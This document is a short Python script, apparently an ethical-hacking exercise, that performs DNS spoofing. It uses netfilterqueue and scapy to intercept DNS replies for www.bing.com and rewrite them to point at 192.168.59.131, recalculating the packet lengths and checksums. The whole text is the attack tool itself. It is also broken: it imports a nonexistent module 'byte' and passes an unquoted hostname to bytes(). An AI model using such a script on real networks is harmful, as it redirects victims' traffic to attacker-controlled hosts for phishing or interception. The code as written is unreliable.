#!/usr/bin/env python3
import byte
import netfilterqueue
import scapy.all as scapy
def process_pkt(pkt):
    scapy_pkt = scapy.IP(pkt.get_payload())
    if scapy_pkt.haslayer(scapy.DNSRR):
        qname = scapy_pkt[scapy.DNSQR].qname
        if bytes(www.bing.com) in qname:
            print("[+] spoofing target.")
            answer = scapy.DNSRR(rrname = qname , rdata = "192.168.59.131")
            scapy_pkt[scapy.DNS].an = answer
            scapy_pkt[scapy.DNS].ancount = 1

            del scapy_pkt[scapy.IP].len
            del scapy_pkt[scapy.IP].chksum
            del scapy_pkt[scapy.UDP].len
            del scapy_pkt[scapy.UDP].chksum

            pkt.set_payload(bytes(scapy_pkt))
    pkt.accept()
queue = netfilterqueue.NetfilterQueue()
queue.bind(0, process_pkt)
queue.run()